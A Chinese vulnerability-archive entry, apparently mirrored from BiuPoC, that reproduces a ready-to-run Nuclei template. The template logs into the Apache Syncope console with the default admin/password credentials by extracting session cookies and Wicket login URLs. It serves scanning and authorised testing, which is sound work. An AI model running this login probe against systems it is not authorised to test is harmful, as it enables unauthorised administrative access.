---
title: 'apache-syncope-default-login: Apache Syncope - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Syncope
published: '2026-03-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-syncope-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BNPxiDDT5LMBfaCGAiz2TMCF2CnzPbtcMADcF2QPeQ3UEBMtsHqpvB-74M-QyoeZVJzJSjhedm0xIz-PtpYXiCie6EUTFw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-syncope-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-syncope-default-login_29006
- https://s4e.io/tools/apache-syncope-default-login-scanner
- https://syncope.apache.org/docs/getting-started.html
- https://syncope.apache.org/demo
- https://www.secpod.com/blog/one-key-to-rule-them-all-apache-syncope-flaw-leaves-passwords-wide-open/
- https://github.com/apache/syncope
---

# apache-syncope-default-login: Apache Syncope - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BNPxiDDT5LMBfaCGAiz2TMCF2CnzPbtcMADcF2QPeQ3UEBMtsHqpvB-74M-QyoeZVJzJSjhedm0xIz-PtpYXiCie6EUTFw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Syncope
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

The Apache Syncope server is configured with default administrative credentials, allowing an attacker to perform unauthorized operations. This template verifies the use of the default username admin and password password.

## PoC

```yaml
id: apache-syncope-default-login

info:
  name: Apache Syncope - Default Login
  author: icarot
  severity: high
  description: |
    The Apache Syncope server is configured with default administrative credentials, allowing an attacker to perform unauthorized operations. This template verifies the use of the default username admin and password password.
  reference:
    - https://github.com/apache/syncope
  metadata:
    verified: true
    vendor: apache
    product: syncope
  tags: apache,syncope,default-login

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /syncope-console/login HTTP/1.1
        Host: {{Hostname}}
        Cookie: JSESSIONID=333333444444AAAA555555556666;

      - |
        GET /syncope-console{{location}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: jsessionid
        group: 1
        part: header_1
        regex:
          - 'Set-Cookie: (?<jsessionid>JSESSIONID=\w+);'
        internal: true

      - type: regex
        name: location
        group: 1
        part: header_1
        regex:
          - 'Location: .(?<location>\/login\?\d+)'
        internal: true

      - type: regex
        name: loginsubmit
        group: 1
        part: body_2
        regex:
          - '.(?<loginsubmit>\/login\?[0-9]-[0-9].[0-9]-login-submit)'
        internal: true

  - raw:
      - |
        POST /syncope-console{{loginsubmit}} HTTP/1.1
        Host: {{Hostname}}
        Wicket-Ajax: true
        Wicket-Ajax-BaseURL: {{location}}
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Origin: {{RootURL}}

        username={{username}}&password={{password}}&language=0&domain=0&p%3A%3Asubmit=1

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<ajax-response><redirect><![CDATA[.]]></redirect></ajax-response>'
          - '<ajax-response><redirect><![CDATA[../]]></redirect></ajax-response>'
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100851ece28e574eb7f80c307fa5e9d665439c8d3cf49659bb31fdb5c61d99e430702202bb55d788e4d556a9c38d2e484005520adb614fb1fbedd167f2762e9e9e3c423:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-syncope-default-login-apache-syncope-default-login.yaml`](../../pocs/2026/2026_apache-syncope-default-login-apache-syncope-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-syncope-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/apache-syncope-default-login_29006
- https://s4e.io/tools/apache-syncope-default-login-scanner
- https://syncope.apache.org/docs/getting-started.html
- https://syncope.apache.org/demo
- https://www.secpod.com/blog/one-key-to-rule-them-all-apache-syncope-flaw-leaves-passwords-wide-open/
- https://github.com/apache/syncope
